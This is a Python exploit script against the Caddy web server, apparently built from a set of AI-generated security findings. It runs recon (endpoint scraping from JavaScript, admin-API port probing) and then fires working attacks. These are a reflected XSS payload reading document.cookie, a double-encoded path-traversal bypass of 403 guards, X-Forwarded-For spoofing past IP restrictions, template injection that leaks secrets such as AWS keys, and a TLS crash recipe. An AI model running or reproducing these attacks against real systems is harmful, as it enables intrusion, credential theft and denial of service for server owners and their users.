#!/usr/bin/env python3
"""
Caddy Security PoC — F1 through F5
Findings from CLAUDE-SECURITY-20261129-143447

Usage:
    # Exploit with a known path
    python3 caddy-poc.py --vuln xss            --target http://target.com --path /preview?body=
    python3 caddy-poc.py --vuln path-traversal --target http://target.com --path /api/
    python3 caddy-poc.py --vuln xff-spoof      --target http://target.com --path /admin/
    python3 caddy-poc.py --vuln template-injection --target http://target.com

    # Recon first, then exploit
    python3 caddy-poc.py --vuln xss            --target http://target.com --recon
    python3 caddy-poc.py --vuln path-traversal --target http://target.com --recon
    python3 caddy-poc.py --vuln xff-spoof      --target http://target.com --recon
    python3 caddy-poc.py --vuln all            --target http://target.com --recon

Options:
    --recon             Discover paths before exploiting
    --no-verify-ssl     Skip TLS certificate validation
    --user-agent UA     Custom User-Agent (default: Chrome)
    --cookies K=V       Cookie header (repeatable)
    --header K:V        Extra request header (repeatable)
    --output FILE       Write findings to file
    --rate-limit N      Max requests per second

NOTE: Only use against systems you own or have explicit written authorisation to test.
"""

import argparse
import os
import re
import ssl
import textwrap
import time
import urllib.request
import urllib.error
from urllib.parse import urljoin, urlparse, quote

# ── globals (set from args in main) ──────────────────────────────────────────
_ua           = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
_ssl_ctx      = None
_extra_hdrs   = {}
_rate_limit   = 0.0
_last_req_ts  = 0.0
_output_fh    = None   # kept open for the duration of the run
_js_cache     = {}     # base_url → endpoints, so recon_js runs once per target

# ── colours ───────────────────────────────────────────────────────────────────
RED     = "\033[91m"
GREEN   = "\033[92m"
YELLOW  = "\033[93m"
CYAN    = "\033[96m"
MAGENTA = "\033[95m"
BOLD    = "\033[1m"
RESET   = "\033[0m"

def banner(title, cve=None):
    line = "─" * 60
    _p(f"\n{BOLD}{CYAN}{line}{RESET}")
    _p(f"{BOLD}{CYAN}  {title}{RESET}")
    if cve:
        _p(f"{CYAN}  {cve}{RESET}")
    _p(f"{BOLD}{CYAN}{line}{RESET}\n")

def rbanner(title): _p(f"\n  {BOLD}{MAGENTA}[RECON] {title}{RESET}")
def ok(m):   _p(f"  {GREEN}[+]{RESET} {m}")
def fail(m): _p(f"  {RED}[-]{RESET} {m}")
def info(m): _p(f"  {YELLOW}[*]{RESET} {m}")
def req(m):  _p(f"  {CYAN}[>]{RESET} {m}")
def hit(m):  _p(f"  {MAGENTA}[!]{RESET} {m}")

def _p(line):
    print(line)
    if _output_fh:
        _output_fh.write(re.sub(r'\033\[[0-9;]*m', '', line) + "\n")
        _output_fh.flush()

# ── wordlists ─────────────────────────────────────────────────────────────────
API_PREFIXES = [
    "api", "v1", "v2", "v3", "v4",
    "app", "service", "services", "rest",
    "proxy", "internal", "backend", "gateway",
]

PROTECTED_PATHS = [
    "admin", "admin/users", "admin/config", "admin/settings",
    "internal", "internal/config",
    "private", "private/data",
    "config", "settings", "debug",
    "metrics", "health", "healthz",
    "management", "manage", "console", "dashboard",
    "users", "accounts", "panel", "control",
    "system", "secret", "secure", "restricted",
]

REFLECT_PARAMS = [
    "content", "q", "query", "text", "md", "markdown",
    "body", "message", "preview", "input", "search",
    "s", "data", "value", "note", "desc",
]

PAGES_TO_CHECK = [
    "/", "/index", "/home", "/about", "/search",
    "/preview", "/render", "/docs", "/help",
    "/blog", "/post", "/page", "/article",
]

CADDY_ADMIN_PATHS = [
    "/config/", "/id/", "/stop", "/load", "/adapt", "/metrics",
    "/reverse_proxy/upstreams",
    "/pki/ca/local", "/pki/ca/local/certificates",
    "/debug/pprof/", "/debug/pprof/cmdline", "/debug/pprof/profile",
    "/debug/pprof/symbol", "/debug/pprof/trace", "/debug/vars",
]
CADDY_ADMIN_PORTS = [2019, 2020, 2021, 2022, 2023, 8080, 8443]

_JS_ENDPOINT_RE = [
    re.compile(r'''["'`](\/[a-zA-Z0-9_/.-]{3,80})["'`]'''),
    re.compile(r'''fetch\s*\(\s*["'`](\/[^"'`\s]{3,80})["'`]'''),
    re.compile(r'''axios\.[a-z]+\s*\(\s*["'`](\/[^"'`\s]{3,80})["'`]'''),
    re.compile(r'''url\s*[=:]\s*["'`](\/[^"'`\s]{3,80})["'`]'''),
    re.compile(r'''path\s*[=:]\s*["'`](\/[^"'`\s]{3,80})["'`]'''),
    re.compile(r'''endpoint\s*[=:]\s*["'`](\/[^"'`\s]{3,80})["'`]'''),
    re.compile(r'''href\s*[=:]\s*["'`](\/[^"'`\s]{3,80})["'`]'''),
    re.compile(r'''["'`]((?:api|v[0-9]|admin|internal|service)\/[a-zA-Z0-9_/.-]{2,60})["'`]'''),
    re.compile(r'''(?:path|route)\s*:\s*["'`](\/[a-zA-Z0-9_/:-]{3,80})["'`]'''),
    re.compile(r'''router\.[a-z]+\s*\(\s*["'`](\/[^"'`\s]{3,80})["'`]'''),
    re.compile(r'''app\.[a-z]+\s*\(\s*["'`](\/[^"'`\s]{3,80})["'`]'''),
]

_SKIP_EXT = {".png",".jpg",".jpeg",".gif",".svg",".ico",
             ".woff",".woff2",".ttf",".eot",".css",".map"}
_SKIP_PFX = ("//","http://","https://","data:","blob:","#","mailto:")

# ── HTTP helpers ──────────────────────────────────────────────────────────────
def _throttle():
    global _last_req_ts
    if _rate_limit > 0:
        elapsed = time.time() - _last_req_ts
        if elapsed < _rate_limit:
            time.sleep(_rate_limit - elapsed)
    _last_req_ts = time.time()

def _build_headers(extra=None):
    h = {"User-Agent": _ua}
    h.update(_extra_hdrs)
    if extra:
        h.update(extra)
    return h

def get(url, headers=None, timeout=5):
    _throttle()
    try:
        rq = urllib.request.Request(url, headers=_build_headers(headers))
        with urllib.request.urlopen(rq, timeout=timeout, context=_ssl_ctx) as r:
            return r.status, r.read().decode(errors="replace"), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace"), dict(e.headers)
    except urllib.error.URLError as e:
        reason = str(e.reason)
        return (-1 if "timeout" in reason.lower() else -2), f"error: {reason}", {}
    except Exception as e:
        return -3, f"error: {e}", {}

def post(url, data, headers=None, timeout=5):
    _throttle()
    h = _build_headers(headers)
    h["Content-Type"] = "application/x-www-form-urlencoded"
    encoded = data.encode() if isinstance(data, str) else data
    try:
        rq = urllib.request.Request(url, data=encoded, headers=h, method="POST")
        with urllib.request.urlopen(rq, timeout=timeout, context=_ssl_ctx) as r:
            return r.status, r.read().decode(errors="replace"), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace"), dict(e.headers)
    except urllib.error.URLError as e:
        reason = str(e.reason)
        return (-1 if "timeout" in reason.lower() else -2), f"error: {reason}", {}
    except Exception as e:
        return -3, f"error: {e}", {}

def is_ok(code):
    return code > 0

def is_caddy(headers):
    return "caddy" in headers.get("Server", "").lower()

# ── JS extraction ─────────────────────────────────────────────────────────────
def _keep_path(s):
    return not any(s.startswith(p) for p in _SKIP_PFX) and \
           os.path.splitext(s.split("?")[0])[-1].lower() not in _SKIP_EXT

def extract_endpoints_from_js(body):
    hits = set()
    for pat in _JS_ENDPOINT_RE:
        for m in pat.finditer(body):
            c = "/" + m.group(1).lstrip("/").rstrip("/")
            if len(c) > 2 and _keep_path(c):
                hits.add(c)
    return sorted(hits)

def find_js_files(base):
    seeds = ["/", "/index.html", "/app", "/static/js/", "/assets/"]
    seen, urls = set(), []
    pat = re.compile(r'<script[^>]+src=["\']([^"\']+\.js[^"\']*)["\']', re.I)
    for seed in seeds:
        code, body, _ = get(base + seed, timeout=4)
        if code != 200:
            continue
        for src in pat.findall(body):
            abs_url = urljoin(base + seed, src)
            if abs_url not in seen and urlparse(abs_url).netloc == urlparse(base).netloc:
                seen.add(abs_url)
                urls.append(abs_url)
    return urls

def recon_js(base):
    if base in _js_cache:
        return _js_cache[base]

    rbanner("JS file crawl + endpoint extraction")
    js_urls = find_js_files(base)
    if not js_urls:
        info("No JS files found on seed pages")
        _js_cache[base] = []
        return []

    info(f"Found {len(js_urls)} JS file(s) — extracting endpoints ...")
    all_eps = set()
    for js_url in js_urls:
        code, body, _ = get(js_url, timeout=6)
        if code != 200 or not body:
            continue
        eps = extract_endpoints_from_js(body)
        if eps:
            info(f"  {js_url.split('/')[-1]} → {len(eps)} endpoint(s)")
            all_eps.update(eps)

    if not all_eps:
        info("No path-like strings extracted from JS")
        _js_cache[base] = []
        return []

    endpoints = sorted(all_eps)
    ok(f"Extracted {len(endpoints)} unique path(s) from JS")
    for ep in endpoints[:30]:
        _p(f"      {CYAN}{ep}{RESET}")
    if len(endpoints) > 30:
        info(f"  ... and {len(endpoints) - 30} more")
    _js_cache[base] = endpoints
    return endpoints

# ── recon: admin API ──────────────────────────────────────────────────────────
def recon_admin(base):
    rbanner("Probing for exposed Caddy admin API")
    host = urlparse(base).hostname
    exposed = []

    info(f"Checking {len(CADDY_ADMIN_PORTS)} ports on {host} ...")
    for port in CADDY_ADMIN_PORTS:
        url = f"http://{host}:{port}/config/"
        code, body, hdrs = get(url, timeout=3)
        if code in (200, 401, 403) and \
           ("caddy" in hdrs.get("Server","").lower() or '"apps"' in body or '"logging"' in body):
            hit(f"Admin API EXPOSED: http://{host}:{port}  (HTTP {code})")
            exposed.append(f"http://{host}:{port}")

    if not exposed:
        info("Admin API not found on common ports")
        return []

    _p("")
    info(f"Probing {len(CADDY_ADMIN_PATHS)} admin paths ...")
    for ab in exposed:
        for apath in CADDY_ADMIN_PATHS:
            code, body, _ = get(f"{ab}{apath}", timeout=3)
            if code in (200, 405):
                hit(f"HTTP {code}  {ab}{apath}")
                if code == 200 and len(body) < 500:
                    _p(f"      {RED}{body.strip()[:200]}{RESET}")
    return exposed

# ── recon: F1 ─────────────────────────────────────────────────────────────────
def recon_f1(base):
    rbanner("Searching for reflected markdown endpoints (F1 / XSS)")
    hits = []
    js_eps = recon_js(base)
    _p("")
    pages = list(dict.fromkeys(PAGES_TO_CHECK + [ep.split("?")[0] for ep in js_eps]))

    # probe value: safe markdown that produces a recognisable HTML tag
    # URL-encoded so * characters don't get rejected by strict servers
    probe_raw  = "**recon_test**"
    probe_enc  = quote(probe_raw, safe="")

    info(f"Probing {len(pages)} pages × {len(REFLECT_PARAMS)} params (GET + POST) ...")
    for page in pages:
        for param in REFLECT_PARAMS:
            # GET
            code, body, _ = get(f"{base}{page}?{param}={probe_enc}", timeout=4)
            if code == 200 and "<strong>recon_test</strong>" in body:
                ep = f"{page}?{param}="
                hit(f"Markdown reflected at: {ep}  (GET)")
                hits.append(("GET", ep))
                continue
            # POST — forms may only reflect via POST
            code, body, _ = post(f"{base}{page}", f"{param}={probe_enc}", timeout=4)
            if is_ok(code) and "<strong>recon_test</strong>" in body:
                hit(f"Markdown reflected at: {page} param={param}  (POST)")
                hits.append(("POST", page, param))

    if hits:
        ok(f"Found {len(hits)} vulnerable endpoint(s)")
    else:
        info("No reflected markdown found — supply a known endpoint with --path")
    return hits

# ── recon: F2 ─────────────────────────────────────────────────────────────────
def recon_f2(base):
    rbanner("Searching for API prefixes with path guards (F2)")
    active, guarded = [], []

    js_eps       = recon_js(base)
    _p("")
    js_prefixes  = {ep.strip("/").split("/")[0] for ep in js_eps if ep.strip("/")}
    js_protected = {"/".join(ep.strip("/").split("/")[1:]) for ep in js_eps
                    if len(ep.strip("/").split("/")) >= 2}

    all_prefixes  = list(dict.fromkeys(API_PREFIXES + sorted(js_prefixes)))
    all_protected = list(dict.fromkeys(PROTECTED_PATHS + sorted(p for p in js_protected if p)))

    info(f"Probing {len(all_prefixes)} prefixes ({len(js_prefixes)} from JS) ...")
    for prefix in all_prefixes:
        code, _, _ = get(f"{base}/{prefix}/", timeout=4)
        if is_ok(code) and code != 404:
            active.append(f"/{prefix}")
            info(f"  /{prefix}/ → HTTP {code}")

    if not active:
        info("No active API prefixes found")
        return [], []

    _p("")
    info(f"Probing {len(all_protected)} protected paths under {len(active)} prefix(es) ...")
    for prefix in active:
        for ppath in all_protected:
            code, _, _ = get(f"{base}{prefix}/{ppath}", timeout=4)
            if code == 403:
                guarded.append((prefix, ppath))
                hit(f"{prefix}/{ppath} → HTTP 403 — testing traversal bypass ...")
                exploit_url = f"{base}{prefix}/%252e%252e/{ppath}"
                ecode, ebody, _ = get(exploit_url, timeout=4)
                if ecode == 200:
                    ok(f"  {RED}BYPASS CONFIRMED: {exploit_url}{RESET}")
                    ok(f"  Response: {ebody.strip()[:100]}")
                else:
                    info(f"  Bypass returned HTTP {ecode}")

    if not guarded:
        info("No guarded paths found")
    return active, guarded

# ── recon: F4 ─────────────────────────────────────────────────────────────────
def recon_f4(base):
    rbanner("Searching for IP-restricted paths vulnerable to XFF spoofing (F4)")
    spoof_ips = ["10.0.0.1", "10.0.0.2", "172.16.0.1", "192.168.1.1", "127.0.0.1", "::1"]

    js_eps      = recon_js(base)
    _p("")
    probe_paths = list(dict.fromkeys(["/"] + [f"/{p}" for p in PROTECTED_PATHS[:12]] + js_eps))
    spoofable   = []

    info(f"Probing {len(probe_paths)} paths ({len(js_eps)} from JS) ...")
    for path in probe_paths:
        url = f"{base}{path}"
        base_code, base_body, _ = get(url, timeout=4)
        if not is_ok(base_code):
            continue
        for spoof_ip in spoof_ips:
            for xff in [spoof_ip, f"{spoof_ip}, 203.0.113.5"]:
                scode, sbody, _ = get(url, headers={"X-Forwarded-For": xff}, timeout=4)
                # flag on status change OR significant body change (same-code auth bypass)
                status_changed = scode != base_code
                body_changed   = abs(len(sbody) - len(base_body)) > 50
                if status_changed or body_changed:
                    label = "(CDN) " if "," in xff else ""
                    change_desc = f"HTTP {base_code}→{scode}" if status_changed else f"body delta {abs(len(sbody)-len(base_body))}B"
                    hit(f"{path}: {change_desc} {label}XFF: {xff}")
                    spoofable.append((path, xff, base_code, scode, sbody))
                    break
            else:
                continue
            break

    if not spoofable:
        info("No IP-restricted paths found")
        info("Note: spoof only works if the target trusts your IP as a proxy")
    return spoofable

# ── recon: F5 ─────────────────────────────────────────────────────────────────
def recon_f5(base):
    rbanner("Detecting Caddy template middleware on proxied responses (F5)")
    js_eps = recon_js(base)
    _p("")
    probe_paths = list(dict.fromkeys(
        ["/", "/index", "/index.html", "/home", "/api/", "/app/"] + js_eps
    ))
    info(f"Checking {len(probe_paths)} paths ({len(js_eps)} from JS) ...")

    caddy_seen = False
    html_paths = []
    for path in probe_paths:
        code, body, hdrs = get(f"{base}{path}", timeout=4)
        if not is_ok(code):
            continue
        if is_caddy(hdrs) and not caddy_seen:
            hit(f"Server: {hdrs.get('Server','')} — confirmed Caddy")
            caddy_seen = True
        if code == 200 and "text/html" in hdrs.get("Content-Type", ""):
            html_paths.append(path)

    if not caddy_seen:
        info("Server header does not confirm Caddy")
    if html_paths:
        info("F5 cannot be confirmed passively — requires backend control (RCE on upstream)")
        info("Inject {{env \"SECRET_KEY\"}} into a backend HTML response and check output:")
        for p in html_paths:
            info(f"  {base}{p}")
    return html_paths

# ── F1: XSS via {{markdown}} ──────────────────────────────────────────────────
def poc_f1(target, path=None, recon=False, admin_exposed=None):
    banner("F1 — XSS via {{markdown}} template function",
           "CWE-79 | modules/caddyhttp/templates/tplcontext.go:377")
    base = target.rstrip("/")
    info(f"Target: {base}\n")

    get_endpoints  = []   # list of "path?param=" strings
    post_endpoints = []   # list of (page, param) tuples

    if recon:
        hits = recon_f1(base)
        _p("")
        for h in hits:
            if h[0] == "GET":
                get_endpoints.append(h[1])
            else:
                post_endpoints.append((h[1], h[2]))

    # --path always adds a GET endpoint
    if path:
        ep = path if path.endswith("=") else path
        if ep not in get_endpoints:
            get_endpoints.append(ep)

    if not get_endpoints and not post_endpoints:
        info("No reflected markdown endpoints found — supply one with --path")
        info("Example: --path /preview?body=  or  --path /search?q=")
        return

    for ep in get_endpoints:
        probe_url = f"{base}{ep}{quote('**hello**', safe='')}"
        req(f"GET {probe_url}  (probe: safe markdown)")
        code, body, _ = get(probe_url)
        if "<strong>hello</strong>" in body:
            ok(f"HTTP {code} — markdown rendered → endpoint is vulnerable")
            xss_url = f"{base}{ep}%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E"
            req(f"GET {xss_url}  (XSS payload)")
            code2, body2, _ = get(xss_url)
            if "<script>alert('XSS')" in body2:
                ok(f"HTTP {code2} — {RED}XSS CONFIRMED{RESET}")
                ok(f"Payload unescaped in response body at {base}{ep}")
                info(f"Browser PoC: {base}{ep}%3Cimg%20src%3Dx%20onerror%3Dalert(document.cookie)%3E")
            else:
                fail(f"HTTP {code2} — payload was escaped or stripped")
        else:
            fail(f"HTTP {code} — markdown not reflected at {ep}")
        _p("")

    for page, param in post_endpoints:
        probe_data = f"{param}={quote('**hello**', safe='')}"
        req(f"POST {base}{page}  data={probe_data}  (probe: safe markdown)")
        code, body, _ = post(f"{base}{page}", probe_data)
        if "<strong>hello</strong>" in body:
            ok(f"HTTP {code} — markdown rendered via POST → endpoint is vulnerable")
            xss_data = f"{param}=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E"
            req(f"POST {base}{page}  data={xss_data}  (XSS payload)")
            code2, body2, _ = post(f"{base}{page}", xss_data)
            if "<script>alert('XSS')" in body2:
                ok(f"HTTP {code2} — {RED}XSS CONFIRMED (POST){RESET}")
            else:
                fail(f"HTTP {code2} — payload was escaped or stripped")
        else:
            fail(f"HTTP {code} — markdown not reflected via POST at {page}")
        _p("")


# ── F2: path traversal via regex rewrite ─────────────────────────────────────
def poc_f2(target, path=None, recon=False, admin_exposed=None):
    banner("F2 — Path traversal via path_regexp rewrite",
           "CWE-22 | modules/caddyhttp/rewrite/rewrite.go:609")
    base = target.rstrip("/")
    info(f"Target: {base}\n")

    if recon:
        _, guards = recon_f2(base)
        if not guards:
            info("No exploitable path guards found")
        return

    api_prefix = (path or "/api").rstrip("/")
    info(f"API prefix: {api_prefix}")
    info("Probing for 403-guarded paths and testing double-encoded traversal bypass ...\n")

    found_any = False
    for ppath in PROTECTED_PATHS:
        normal_url  = f"{base}{api_prefix}/{ppath}"
        exploit_url = f"{base}{api_prefix}/%252e%252e/{ppath}"
        code_n, _, _ = get(normal_url, timeout=4)
        if code_n != 403:
            continue
        found_any = True
        req(f"GET {normal_url}  → HTTP {code_n}  (guard active)")
        req(f"GET {exploit_url}  (bypass)")
        code_e, body_e, _ = get(exploit_url, timeout=4)
        if code_e == 200:
            ok(f"HTTP {code_e} — {RED}PATH TRAVERSAL CONFIRMED{RESET}")
            ok(f"Response: {body_e.strip()[:200]}")
        else:
            info(f"HTTP {code_e} — guard not bypassed on this path")
        _p("")

    if not found_any:
        info(f"No 403-guarded paths found under {api_prefix}")
        info("Try a different prefix with --path, e.g. --path /v1/  or use --recon")


# ── F3: nil pointer dereference in on-demand TLS ─────────────────────────────
def poc_f3(target, path=None, recon=False, admin_exposed=None):
    banner("F3 — Nil pointer dereference in on-demand TLS DecisionFunc",
           "CWE-476 | modules/caddytls/automation.go:338")
    info("F3 crashes the Caddy process on the first TLS handshake to an uncached domain.")
    info("Cannot be triggered passively — requires the target to have this config:\n")

    for line in textwrap.dedent("""\
        {
          "apps": { "tls": { "automation": {
            "on_demand": {},        <-- non-nil but no permission field
            "policies": [{
              "subjects": [],       <-- wildcard / default policy
              "on_demand": true,
              "issuers": [{"module": "acme"}]
            }]
          }}}
        }
    """).splitlines():
        _p(f"    {line}")

    _p("")
    info("Crash path:")
    info("  Provision: OnDemand != nil, permission == nil → noProtections=true")
    info("  DecisionFunc closure captures nil permission pointer")
    info("  First TLS handshake → nil.CertificateAllowed() → PANIC → process crash")
    info("  All TLS connections fail until process restarts")
    _p("")
    info(f"To test: open a TLS connection to {target} for a domain not yet cached")
    info("If the process crashes (connection reset, 502 from upstream), F3 is confirmed")


# ── F4: XFF spoofing ──────────────────────────────────────────────────────────
def poc_f4(target, path=None, recon=False, admin_exposed=None):
    banner("F4 — X-Forwarded-For spoofing bypasses client_ip access control",
           "CWE-290 | modules/caddyhttp/server.go:1954")
    base = target.rstrip("/")
    info(f"Target: {base}\n")

    if recon:
        if admin_exposed:
            for ab in admin_exposed:
                code, body, _ = get(f"{ab}/config/apps/http/servers", timeout=3)
                if code == 200 and "trusted_proxies" in body:
                    hit(f"trusted_proxies config found at {ab}:")
                    _p(f"      {YELLOW}{body.strip()[:300]}{RESET}\n")
        spoofable = recon_f4(base)
        if spoofable:
            _p("")
            info("Exploiting discovered paths ...")
            for (spath, xff, orig, spoof, sbody) in spoofable:
                ok(f"{RED}{spath}: HTTP {orig} → HTTP {spoof}  XFF: {xff}{RESET}")
                ok(f"Response: {sbody.strip()[:200]}")
        return

    probe_path = (path or "/").lstrip("/")
    url = f"{base}/{probe_path}"
    info(f"Probing: {url}\n")

    req(f"GET {url}  (baseline — no XFF)")
    code_c, body_c, _ = get(url)
    if not is_ok(code_c):
        fail(f"HTTP {code_c} — {body_c.strip()[:80]}")
        return
    info(f"HTTP {code_c} — {body_c.strip()[:100]}")

    _p("")
    spoofed = False
    for spoof, label in [
        ("10.0.0.1",             "RFC1918 /8"),
        ("172.16.0.1",           "RFC1918 /12"),
        ("192.168.1.1",          "RFC1918 /16"),
        ("10.0.0.1, 203.0.113.5","CDN spoof (prepend internal, append real)"),
    ]:
        req(f"GET {url}  XFF: {spoof}  ({label})")
        code_s, body_s, _ = get(url, headers={"X-Forwarded-For": spoof})
        if code_s != code_c:
            ok(f"HTTP {code_s} — {RED}RESPONSE CHANGED — XFF spoof effective{RESET}")
            ok(f"Response: {body_s.strip()[:200]}")
            spoofed = True
            break
        else:
            info(f"HTTP {code_s} — no change")
    if not spoofed:
        fail("No response change detected — target may not be vulnerable or your IP is not trusted")


# ── F5: template injection via proxy ─────────────────────────────────────────
def poc_f5(target, path=None, recon=False, admin_exposed=None):
    banner("F5 — Env var exfiltration via {{env}} in proxied backend responses",
           "CWE-1336 | modules/caddyhttp/templates/tplcontext.go:279")
    base = target.rstrip("/")
    info(f"Target: {base}\n")

    if recon:
        if admin_exposed:
            for ab in admin_exposed:
                code, body, _ = get(f"{ab}/reverse_proxy/upstreams", timeout=3)
                if code == 200:
                    hit(f"Reverse proxy upstreams via admin API at {ab}:")
                    _p(f"      {YELLOW}{body.strip()[:300]}{RESET}\n")
        recon_f5(base)
        return

    probe_path = path or "/"
    url = f"{base}{probe_path}"
    req(f"GET {url}")
    code, body, hdrs = get(url)

    if not is_ok(code):
        fail(f"HTTP {code} — could not reach target")
        return

    if is_caddy(hdrs):
        hit(f"Server: {hdrs.get('Server','')} — confirmed Caddy")

    if "{{" in body:
        info(f"HTTP {code} — raw {{{{ }}}} literals in response — templates NOT executing here")
    else:
        info(f"HTTP {code} — cannot confirm passively")

    _p("")
    info("F5 requires control of the upstream backend (RCE or config access).")
    info("Inject the following into any HTML response the backend serves:")
    _p(f"\n      {RED}{{{{env \"DATABASE_URL\"}}}}{RESET}")
    _p(f"      {RED}{{{{env \"AWS_ACCESS_KEY_ID\"}}}}{RESET}")
    _p(f"      {RED}{{{{env \"SECRET_KEY\"}}}}{RESET}\n")
    info("If Caddy's templates middleware is active on this route, the values")
    info("will be substituted into the response body seen by every visitor.")


# ── main ──────────────────────────────────────────────────────────────────────
FINDINGS = {
    "xss":                (poc_f1, "XSS via {{markdown}} template function"),
    "path-traversal":     (poc_f2, "Path traversal via path_regexp rewrite"),
    "nil-pointer":        (poc_f3, "Nil pointer dereference in on-demand TLS"),
    "xff-spoof":          (poc_f4, "X-Forwarded-For IP spoofing bypasses client_ip guard"),
    "template-injection": (poc_f5, "Env var exfiltration via proxied template execution"),
}
ADMIN_RELEVANT = {"xff-spoof", "template-injection"}

def main():
    global _ua, _ssl_ctx, _extra_hdrs, _rate_limit, _output_fh

    parser = argparse.ArgumentParser(
        description="Caddy Security PoC — remote exploit tool for F1–F5",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="\n".join(f"  {k}: {v[1]}" for k, v in FINDINGS.items()),
    )
    parser.add_argument("--vuln",   choices=list(FINDINGS.keys()) + ["all"],
                        required=True, metavar="VULN",
                        help="xss | path-traversal | nil-pointer | xff-spoof | template-injection | all")
    parser.add_argument("--target", metavar="URL", required=True,
                        help="Target base URL, e.g. http://target.com")
    parser.add_argument("--path",   metavar="PATH", default=None,
                        help="Path to probe (default: vuln-specific wordlist)")
    parser.add_argument("--recon",  action="store_true",
                        help="Discover paths before exploiting")
    parser.add_argument("--no-verify-ssl", action="store_true",
                        help="Skip TLS certificate verification")
    parser.add_argument("--user-agent",    metavar="UA",   default=None)
    parser.add_argument("--cookies", metavar="K=V", action="append", default=[],
                        help="Cookie (repeatable)")
    parser.add_argument("--header",  metavar="K:V", action="append", default=[],
                        help="Extra request header (repeatable)")
    parser.add_argument("--output",  metavar="FILE", default=None,
                        help="Write findings to file")
    parser.add_argument("--rate-limit", metavar="N", type=float, default=0,
                        help="Max requests per second")
    args = parser.parse_args()

    if args.user_agent:
        _ua = args.user_agent
    if args.no_verify_ssl:
        _ssl_ctx = ssl._create_unverified_context()
    if args.output:
        _output_fh = open(args.output, "w")
    if args.rate_limit > 0:
        _rate_limit = 1.0 / args.rate_limit
    for h in args.header:
        if ":" in h:
            k, v = h.split(":", 1)
            _extra_hdrs[k.strip()] = v.strip()
    if args.cookies:
        _extra_hdrs["Cookie"] = "; ".join(args.cookies)

    vulns = list(FINDINGS.keys()) if args.vuln == "all" else [args.vuln]

    admin_exposed = None
    if args.recon and any(v in ADMIN_RELEVANT for v in vulns):
        admin_exposed = recon_admin(args.target.rstrip("/"))
        _p("")

    try:
        for v in vulns:
            fn, _ = FINDINGS[v]
            fn(target=args.target, path=args.path, recon=args.recon,
               admin_exposed=admin_exposed if v in ADMIN_RELEVANT else None)
            if args.vuln == "all" and v != vulns[-1]:
                _p(f"\n  {YELLOW}Press Enter to continue...{RESET}")
                input()
    except KeyboardInterrupt:
        _p(f"\n{YELLOW}[!] Interrupted{RESET}")
    finally:
        if _output_fh:
            _output_fh.close()
            info(f"Findings written to {args.output}")

if __name__ == "__main__":
    main()
